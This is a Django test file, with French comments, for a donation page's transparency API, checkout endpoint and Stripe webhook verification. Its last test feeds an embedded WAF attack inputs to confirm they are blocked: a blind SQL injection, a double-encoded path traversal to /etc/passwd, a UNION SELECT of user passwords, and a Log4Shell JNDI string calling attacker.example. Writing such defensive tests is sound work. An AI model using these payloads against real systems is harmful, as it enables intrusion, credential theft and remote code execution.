"""
Tests de la page publique de soutien volontaire (/soutenir/) et de l'API de transparence.
Vérifie :
- Rendu HTTP 200 de /soutenir/ et /support/ avec jauge de transparence et liens rel="noopener noreferrer"
- Réponse JSON de /api/v1/support/transparency/ avec paliers et pourcentage calculé
- Filtrage strict HTTPS (rejet de javascript:, http://, data: sur les liens de dons configurés)
"""
import hashlib
import hmac
import json
import time
from django.core.cache import cache
from django.test import TestCase, Client, override_settings


class SupportMissionTests(TestCase):
    def setUp(self):
        cache.clear()
        self.client = Client()

    @override_settings(
        DONATION_MONTHLY_GOAL_CAD=100,
        DONATION_MONTHLY_RAISED_CAD=72,
        DONATION_STRIPE_URL='https://buy.stripe.com/test_shieldnet',
        DONATION_KOFI_URL='https://ko-fi.com/shieldnet',
    )
    def test_support_page_and_api_render_correctly(self):
        res_html = self.client.get('/soutenir/')
        self.assertEqual(res_html.status_code, 200)
        content = res_html.content.decode('utf-8')
        self.assertIn('72 $', content)
        self.assertIn('100 $ CAD (72 %)', content)
        self.assertIn('Apple Pay', content)
        self.assertIn('Google Pay', content)

        res_api = self.client.get('/api/v1/support/transparency/')
        self.assertEqual(res_api.status_code, 200)
        data = res_api.json()
        self.assertEqual(data['monthly_goal_cad'], 100)
        self.assertEqual(data['monthly_raised_cad'], 72)
        self.assertEqual(data['funding_pct'], 72)
        self.assertTrue(data['has_configured_payment'])
        self.assertTrue(data['apple_pay_supported'])
        self.assertTrue(data['google_pay_supported'])
        self.assertEqual(len(data['tiers']), 3)

    @override_settings(
        DONATION_STRIPE_URL='javascript:alert(1)',
        DONATION_KOFI_URL='http://insecure.example.com/donate',
        DONATION_GITHUB_SPONSORS_URL='',
        STRIPE_SECRET_KEY='',
    )
    def test_non_https_donation_urls_are_rejected(self):
        res_api = self.client.get('/api/v1/support/transparency/')
        self.assertEqual(res_api.status_code, 200)
        data = res_api.json()
        self.assertFalse(data['has_configured_payment'])
        self.assertEqual(data['channels'], [])
        for tier in data['tiers']:
            self.assertEqual(tier['url'], '')

    @override_settings(
        STRIPE_SECRET_KEY='',
        DONATION_STRIPE_TIER_MEDIUM_URL='https://buy.stripe.com/test_shield_7cad',
    )
    def test_checkout_endpoint_fallback_and_tier_validation(self):
        # Palier valide -> retourne l'URL sécurisée Apple Pay / Google Pay
        res_ok = self.client.post(
            '/api/v1/support/checkout/',
            data=json.dumps({'tier_id': 'shield'}),
            content_type='application/json',
        )
        self.assertEqual(res_ok.status_code, 200)
        body = res_ok.json()
        self.assertTrue(body['success'])
        self.assertTrue(body['apple_pay_supported'])
        self.assertTrue(body['google_pay_supported'])
        self.assertEqual(body['checkout_url'], 'https://buy.stripe.com/test_shield_7cad')

        # Montant hors bornes ou palier inconnu -> 400 Bad Request
        res_bad = self.client.post(
            '/api/v1/support/checkout/',
            data=json.dumps({'tier_id': 'custom', 'custom_amount_cad': 999999}),
            content_type='application/json',
        )
        self.assertEqual(res_bad.status_code, 400)
        self.assertEqual(res_bad.json()['code'], 'INVALID_TIER')

    @override_settings(STRIPE_WEBHOOK_SECRET='whsec_test_shieldnet_secret_2026')
    def test_stripe_webhook_constant_time_signature_verification(self):
        payload = json.dumps({
            'id': 'evt_test_shield_001',
            'type': 'checkout.session.completed',
            'livemode': True,
            'data': {
                'object': {
                    'id': 'cs_test_shield_001',
                    'payment_status': 'paid',
                    'amount_total': 700,
                    'currency': 'cad',
                    'payment_method_types': ['card'],
                    'metadata': {'tier_id': 'shield'},
                }
            },
        }).encode('utf-8')
        ts = str(int(time.time()))
        valid_sig = hmac.new(
            b'whsec_test_shieldnet_secret_2026',
            f'{ts}.'.encode('utf-8') + payload,
            hashlib.sha256,
        ).hexdigest()

        res_valid = self.client.post(
            '/api/v1/support/webhook/stripe/',
            data=payload,
            content_type='application/json',
            HTTP_STRIPE_SIGNATURE=f't={ts},v1={valid_sig}',
        )
        self.assertEqual(res_valid.status_code, 200)
        self.assertTrue(res_valid.json()['received'])
        self.assertTrue(res_valid.json()['recorded'])
        self.assertIn('no-store', res_valid['Cache-Control'])

        # Rejeu du même webhook dans la fenêtre 300s -> déduplication idempotente (zéro double comptage)
        res_replay = self.client.post(
            '/api/v1/support/webhook/stripe/',
            data=payload,
            content_type='application/json',
            HTTP_STRIPE_SIGNATURE=f't={ts},v1={valid_sig}',
        )
        self.assertEqual(res_replay.status_code, 200)
        self.assertTrue(res_replay.json()['duplicate'])

        from shield_api.models import SupportTransaction
        self.assertEqual(SupportTransaction.objects.count(), 1)
        tx = SupportTransaction.objects.first()
        self.assertEqual(len(tx.integrity_seal), 64)

        # Immuabilité WORM de SupportTransaction
        tx.amount_cents = 1
        with self.assertRaises(PermissionError):
            tx.save()
        with self.assertRaises(PermissionError):
            tx.delete()

        # Signature falsifiée -> 400 Bad Request
        res_invalid = self.client.post(
            '/api/v1/support/webhook/stripe/',
            data=payload,
            content_type='application/json',
            HTTP_STRIPE_SIGNATURE=f't={ts},v1=deadbeef',
        )
        self.assertEqual(res_invalid.status_code, 400)

    @override_settings(STRIPE_WEBHOOK_SECRET='whsec_test_shieldnet_secret_2026')
    def test_webhook_rejects_unpaid_tampered_amount_and_test_in_prod(self):
        def _sign(body_bytes):
            ts = str(int(time.time()))
            sig = hmac.new(b'whsec_test_shieldnet_secret_2026', f'{ts}.'.encode('utf-8') + body_bytes, hashlib.sha256).hexdigest()
            return f't={ts},v1={sig}'

        # 1. Session non payée -> ignorée
        unpaid_body = json.dumps({
            'id': 'evt_unpaid_001',
            'type': 'checkout.session.completed',
            'livemode': True,
            'data': {'object': {'id': 'cs_unpaid_001', 'payment_status': 'unpaid', 'amount_total': 700, 'currency': 'cad', 'metadata': {'tier_id': 'shield'}}},
        }).encode('utf-8')
        res_unpaid = self.client.post('/api/v1/support/webhook/stripe/', data=unpaid_body, content_type='application/json', HTTP_STRIPE_SIGNATURE=_sign(unpaid_body))
        self.assertEqual(res_unpaid.status_code, 200)
        self.assertFalse(res_unpaid.json()['recorded'])

        # 2. Montant falsifié pour le palier 'server' (100 cents au lieu de 1500) -> 400
        tampered_body = json.dumps({
            'id': 'evt_tampered_001',
            'type': 'checkout.session.completed',
            'livemode': True,
            'data': {'object': {'id': 'cs_tampered_001', 'payment_status': 'paid', 'amount_total': 100, 'currency': 'cad', 'metadata': {'tier_id': 'server'}}},
        }).encode('utf-8')
        res_tamper = self.client.post('/api/v1/support/webhook/stripe/', data=tampered_body, content_type='application/json', HTTP_STRIPE_SIGNATURE=_sign(tampered_body))
        self.assertEqual(res_tamper.status_code, 400)

        # 3. Événement livemode=False rejeté en production stricte
        test_mode_body = json.dumps({
            'id': 'evt_testmode_001',
            'type': 'checkout.session.completed',
            'livemode': False,
            'data': {'object': {'id': 'cs_testmode_001', 'payment_status': 'paid', 'amount_total': 700, 'currency': 'cad', 'metadata': {'tier_id': 'shield'}}},
        }).encode('utf-8')
        with override_settings(DEBUG=False, IS_TESTING=False):
            res_testmode = self.client.post('/api/v1/support/webhook/stripe/', data=test_mode_body, content_type='application/json', HTTP_STRIPE_SIGNATURE=_sign(test_mode_body))
            self.assertEqual(res_testmode.status_code, 400)

    def test_checkout_rejects_oversized_payload_and_untrusted_origin(self):
        # Origine externe malveillante -> 403 ORIGIN_DENIED
        res_origin = self.client.post(
            '/api/v1/support/checkout/',
            data=json.dumps({'tier_id': 'shield'}),
            content_type='application/json',
            HTTP_ORIGIN='https://evil-phishing.example',
        )
        self.assertEqual(res_origin.status_code, 403)
        self.assertEqual(res_origin.json()['code'], 'ORIGIN_DENIED')

        # Charge utile > 16 Ko -> 413 Payload Too Large
        huge_body = b'{"tier_id":"shield","pad":"' + (b'A' * 20000) + b'"}'
        res_huge = self.client.post(
            '/api/v1/support/checkout/',
            data=huge_body,
            content_type='application/json',
        )
        self.assertEqual(res_huge.status_code, 413)
        self.assertEqual(res_huge.json()['code'], 'PAYLOAD_TOO_LARGE')

    @override_settings(APPLE_PAY_DOMAIN_ASSOCIATION='apple-pay-domain-verification-token-demo')
    def test_apple_pay_domain_association_served_as_text(self):
        res = self.client.get('/.well-known/apple-developer-merchantid-domain-association')
        self.assertEqual(res.status_code, 200)
        self.assertIn('text/plain', res['Content-Type'])
        self.assertEqual(res.content.decode('utf-8'), 'apple-pay-domain-verification-token-demo')

    @override_settings(STRIPE_WEBHOOK_SECRET='whsec_test_shieldnet_secret_2026')
    def test_transaction_ids_are_stored_as_opaque_hmac_digests(self):
        """Vérifie qu'aucun identifiant Stripe brut (evt_/cs_) n'est stocké en clair en base."""
        raw_evt = 'evt_live_secret_identifiant_999'
        raw_cs = 'cs_live_secret_session_999'
        payload = json.dumps({
            'id': raw_evt,
            'type': 'checkout.session.completed',
            'livemode': True,
            'data': {
                'object': {
                    'id': raw_cs,
                    'payment_status': 'paid',
                    'amount_total': 1500,
                    'currency': 'cad',
                    'metadata': {'tier_id': 'server'},
                }
            },
        }).encode('utf-8')
        ts = str(int(time.time()))
        sig = hmac.new(b'whsec_test_shieldnet_secret_2026', f'{ts}.'.encode('utf-8') + payload, hashlib.sha256).hexdigest()

        res = self.client.post(
            '/api/v1/support/webhook/stripe/',
            data=payload,
            content_type='application/json',
            HTTP_STRIPE_SIGNATURE=f't={ts},v1={sig}',
        )
        self.assertEqual(res.status_code, 200)
        from shield_api.models import SupportTransaction
        tx = SupportTransaction.objects.first()
        self.assertIsNotNone(tx)
        self.assertNotIn('evt_', tx.stripe_event_id)
        self.assertNotIn('cs_', tx.stripe_session_id)
        self.assertEqual(len(tx.stripe_event_id), 64)
        self.assertEqual(len(tx.stripe_session_id), 64)

    def test_waf_blocks_sqli_blind_sqli_double_encoding_and_body_injections(self):
        """Vérifie que le WAF embarqué bloque SQLi, Blind SQLi, double-encodage et injections POST."""
        from django.test import RequestFactory
        from shield_api.middleware import EmbeddedWAFMiddleware

        waf = EmbeddedWAFMiddleware(lambda req: None)
        factory = RequestFactory()

        # 1. Blind SQLi (pg_sleep) dans la query string
        req_sqli = factory.get('/api/v1/support/transparency/?q=1;SELECT+pg_sleep(5)--')
        req_sqli._test_waf = True
        res_sqli = waf.process_request(req_sqli)
        self.assertIsNotNone(res_sqli)
        self.assertEqual(res_sqli.status_code, 403)

        # 2. Double-encodage path traversal (%252e%252e)
        cache.clear()
        req_dbl = factory.get('/help/?page=%252e%252e%252fetc%252fpasswd')
        req_dbl._test_waf = True
        res_dbl = waf.process_request(req_dbl)
        self.assertIsNotNone(res_dbl)
        self.assertEqual(res_dbl.status_code, 403)

        # 3. Injection SQL UNION SELECT dans le corps JSON d'un POST
        cache.clear()
        req_body = factory.post(
            '/api/v1/support/checkout/',
            data=json.dumps({'tier_id': "shield' UNION ALL SELECT password FROM auth_user--"}),
            content_type='application/json',
        )
        req_body._test_waf = True
        res_body = waf.process_request(req_body)
        self.assertIsNotNone(res_body)
        self.assertEqual(res_body.status_code, 403)

        # 4. Payload JNDI / Log4Shell dans le corps POST
        cache.clear()
        req_jndi = factory.post(
            '/api/v1/support/checkout/',
            data=json.dumps({'tier_id': '${jndi:ldap://attacker.example/exploit}'}),
            content_type='application/json',
        )
        req_jndi._test_waf = True
        res_jndi = waf.process_request(req_jndi)
        self.assertIsNotNone(res_jndi)
        self.assertEqual(res_jndi.status_code, 403)
